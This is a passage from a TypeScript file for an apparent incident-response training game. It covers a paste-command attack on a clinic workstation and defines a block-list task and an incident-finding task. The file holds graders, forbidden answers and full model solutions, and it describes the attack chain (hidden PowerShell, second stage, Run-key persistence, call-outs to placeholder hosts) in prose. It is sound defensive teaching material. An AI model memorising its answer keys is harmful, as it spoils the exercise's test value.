  "Client 192.168.10.87 (WS-RECEP-07). Internet rows from the Squid log on SRV-MEDCORE-PRX01 (192.168.10.12); the EMR row from Sysmon 3. Host isolated at 09:31:08 UTC.",
].join("\n");

// ─── M5. The block list and the finding ─────────────────────────────────────────────

export const PASTE_TRAP_M5: MissionTask = {
  type: "mission",
  id: "paste-trap-m5",
  heading: "The Block List and the Finding",
  mentor: MENTOR,
  machine: MACHINE,
  story: "\"Last part,\" Joost says. \"Network wants a block list before lunch, and the review board wants the finding. The board are clinicians and managers: short sentences, every claim from evidence, and the ATT&CK line for the threat intel team.\"",
  objective: "Build the block list without cutting off a supplier, then write the finding with its ATT&CK line.",
  artifacts: [{ id: "hosts", title: "WS-RECEP-07 outbound hosts, 2026-11-23 09:10 to 09:32 UTC (Squid log and Sysmon 3)", format: "mono", body: HOSTS }],
  steps: [
    {
      kind: "iocs", id: "block", xp: 35,
      prompt: "1. Read the hosts WS-RECEP-07 contacted during the incident window.\n2. Add to the notebook every indicator the network team should block: the attacker's hosts and addresses, and the dropped program's file name.\n3. Leave out what belongs to MedCore, the supplier or the supplier's honest services. A wrong block cuts off a business.",
      artifactIds: ["hosts"],
      expect: [
        { type: "domain", value: "static.cartmetrics.example", label: "the host of the injected script" },
        { type: "domain", value: "cfg.tasknode-cdn.example", label: "the second-stage host" },
        { type: "domain", value: "api.meshpoint-sync.example", label: "the host the dropped program calls" },
        { type: "ip", value: "203.0.113.140", label: "the second-stage host's address" },
        { type: "ip", value: "203.0.113.58", label: "the call-out address" },
        { type: "filename", value: "EdgeUpdateHelper.exe", label: "the dropped program" },
      ],
      forbidden: [
        { value: "shop.brouwer-medsupply.example", say: "That is the supplier's real web shop, compromised, not attacker-owned. Blocking it cuts MedCore off from a supplier: tell Brouwer instead, and block the injected script's host." },
        { value: "192.0.2.44", say: "That is the supplier shop's address. The shop is a victim too." },
        { value: "cdn.shopinsight.example", say: "That is the shop's own analytics script, loaded by every visitor before and after the lure. Nothing in the case ties it to the attack." },
        { value: "192.0.2.80", say: "That is the shop's analytics service, not part of the attack." },
        { value: "192.168.10.200", say: "That is MedCore's own EMR server, SRV-MEDCORE-EMR01." },
        { value: "192.168.10.12", say: "That is MedCore's own proxy. Every request passes through it." },
        { value: "192.168.10.87", say: "That is WS-RECEP-07 itself: the affected host goes in the case, not on the block list. It is already isolated." },
      ],
      hint: "Ask of each host: who owns it, and did it serve something only the attack needed?",
      where: "The host table, column by column: the page that loaded the script, the script's host, the hosts PowerShell and the helper talked to, and the internal servers.",
      worked: "Block:\n- `static.cartmetrics.example` (the injected loader)\n- `cfg.tasknode-cdn.example` / `203.0.113.140` (second stage and payload)\n- `api.meshpoint-sync.example` / `203.0.113.58` (the helper's call-out)\n- `EdgeUpdateHelper.exe` (file name, for the EDR hunt)\n\nDo not block: `shop.brouwer-medsupply.example` and `192.0.2.44` (the compromised supplier, tell them), `cdn.shopinsight.example` (the shop's honest analytics), and MedCore's own `192.168.10.x` servers and the isolated PC.",
      debrief: "A watering-hole case puts a victim's site in your logs next to the attacker's. Block the attacker's infrastructure; for the compromised site, notify the owner and, if the business can live without it for a while, ask before you block it. A file name is a weak indicator on its own: use it to hunt, not as proof.",
    },
    {
      kind: "report", id: "finding", xp: 45,
      prompt: "The finding for the incident review, one slot at a time. Short sentences; every claim from the evidence.",
      slots: [
        {
          id: "what", label: "What happened", maxWords: 60, placeholder: "Verdict, host, the lure",
          checks: [
            { label: "States the verdict (true positive)", anyOf: ["true positive"] },
            { label: "Names the compromised supplier site or the fake check", anyOf: ["brouwer-medsupply", "supplier", "fake captcha", "fake check", "verify you are human", "human check"] },
            { label: "Says the user pasted a command (Win+R)", anyOf: ["paste", "win+r", "run box", "run dialog"] },
          ],
          forbidden: [
            { pattern: "re:(?<!not a )\\bfalse positive\\b", say: "A PowerShell stage, a Run value and a 60-second call-out: nothing supports a false positive." },
            { pattern: "re:\\bdownloaded (a|an|the) (file|attachment|installer)\\b.*\\bopened\\b", say: "The user downloaded and opened nothing: she pasted a command. That difference decides the controls." },
          ],
        },
        {
          id: "how", label: "How it ran", maxWords: 70, placeholder: "The command, the stages, the time",
          checks: [
            { label: "Gives the time in UTC (09:13)", anyOf: ["09:13"] },
            { label: "Names PowerShell with a hidden window", anyOf: ["-w hidden", "hidden"] },
            { label: "Names the second stage URL or host", anyOf: ["cfg.tasknode-cdn.example", "tasknode"] },
            { label: "Names the dropped program", anyOf: ["EdgeUpdateHelper"] },
          ],
        },
        {
          id: "evidence", label: "Evidence (cite the sources)", maxWords: 60, placeholder: "Which artifact proves which part",
          checks: [
            { label: "Cites RunMRU", anyOf: ["runmru"] },
            { label: "Cites script block logging (4104)", anyOf: ["4104", "script block"] },
            { label: "Cites Sysmon", anyOf: ["sysmon"] },
            { label: "Cites the proxy log", anyOf: ["proxy", "squid"] },
          ],
        },
        {
          id: "scope", label: "Scope", maxWords: 50, placeholder: "Who else met it, what left the host",
          checks: [
            { label: "Names the other client that saw the lure", anyOf: ["192.168.10.45", "WS-MED-045"] },
            { label: "Names the C2 domain", anyOf: ["api.meshpoint-sync.example", "meshpoint"] },
          ],
        },
        {
          id: "attack", label: "ATT&CK (technique IDs with the behavior each one maps)", maxWords: 50, placeholder: "Txxxx.xxx behavior; ...",
          checks: [
            { label: "Maps the paste to User Execution: Malicious Copy and Paste (T1204.004)", anyOf: ["T1204.004"] },
            { label: "Maps PowerShell (T1059.001)", anyOf: ["T1059.001"] },
            { label: "Maps the Run value (T1547.001)", anyOf: ["T1547.001"] },
          ],
          forbidden: [
            { pattern: "re:\\bT1204\\.002\\b", say: "T1204.002 is a malicious file the user opens. Nothing was downloaded or opened: the user pasted a command, T1204.004." },
            { pattern: "re:\\bT1053(\\.005)?\\b", say: "No scheduled task was made by the attacker. MedCore's Map-Drives task is IT's own." },
          ],
        },
        {
          id: "actions", label: "Recommended actions", maxWords: 70, placeholder: "Contain, eradicate, prevent",
          checks: [
            { label: "Keeps it isolated / removes the Run value and the helper", anyOf: ["isolat", "run value", "run key", "edgeupdatehelper", "reimage"] },
            { label: "Blocks the attacker hosts", anyOf: ["block"] },
            { label: "Tells the supplier their site is compromised", anyOf: ["supplier", "brouwer"] },
            { label: "A control against the paste (training, blocking Run box / PowerShell for users)", anyOf: ["training", "awareness", "run box", "win+r", "constrained language", "applocker", "wdac", "policy"] },
          ],
        },
      ],
      solution: {
        slots: {
          what: "True positive: WS-RECEP-07's user met a fake 'verify you are human' check on the compromised supplier site shop.brouwer-medsupply.example and pasted its command into Win+R.",
          how: "At 09:13:41 UTC explorer.exe started PowerShell with -w hidden, which fetched cfg.tasknode-cdn.example/v/e7741, decoded an XORed block, dropped EdgeUpdateHelper.exe with an HKCU Run value and started it.",
          evidence: "RunMRU in NTUSER.DAT (the command, LastWrite 09:13:41), Sysmon 1/11/13/22 (chain, file, Run value, DNS), PowerShell 4104 (all three blocks), the Squid proxy log (page, script, stages, call-outs).",
          scope: "Only WS-RECEP-07 pasted. WS-MED-045 (192.168.10.45) saw the overlay, copied nothing. The helper called api.meshpoint-sync.example every 60 s and uploaded systeminfo until isolation.",
          attack: "T1204.004 the user pasted the page's command; T1059.001 PowerShell ran the stages; T1027 the layered obfuscation; T1547.001 the HKCU Run value; delivery by T1189 from the supplier site.",
          actions: "Keep WS-RECEP-07 isolated and reimage it; block static.cartmetrics.example, cfg.tasknode-cdn.example and api.meshpoint-sync.example; tell Brouwer their site is compromised; warn staff; block the Run box and PowerShell for front-desk users by policy.",
        },
      },
      hint: "One slot, one job. The checklist looks for the facts, not for length.",
      where: "Everything is in your earlier answers: the site and script, the command and its time, the stages, the helper and its domain, the other client.",
      worked: "What: True positive, a fake human check on the compromised supplier site; the user pasted the command into Win+R.\nHow: 09:13:41 UTC, explorer.exe > PowerShell -w hidden > second stage from cfg.tasknode-cdn.example > XOR-decoded block > EdgeUpdateHelper.exe + Run value.\nEvidence: RunMRU, Sysmon 1/11/13/22, PowerShell 4104, Squid proxy log.\nScope: WS-MED-045 saw it, no paste; C2 api.meshpoint-sync.example every 60 s, systeminfo uploaded.\nATT&CK: T1204.004 (Malicious Copy and Paste), T1059.001, T1027, T1547.001; delivery T1189.\nActions: Isolate and reimage, block the three hosts, tell the supplier, staff warning, block Run box and PowerShell for front-desk users.",
      debrief: "The helper uploaded the PC's system information and ran for 17 minutes with the user's rights, so treat the session as exposed: reset Sanne's password and review what she can reach from that PC. A finding that ends with a control against the paste itself, not only a cleanup, is the one that stops the next one.",
    },
  ],
};

export const PASTE_TRAP_MISSIONS = { m1: PASTE_TRAP_M1, m2: PASTE_TRAP_M2, m3: PASTE_TRAP_M3, m4: PASTE_TRAP_M4, m5: PASTE_TRAP_M5 };
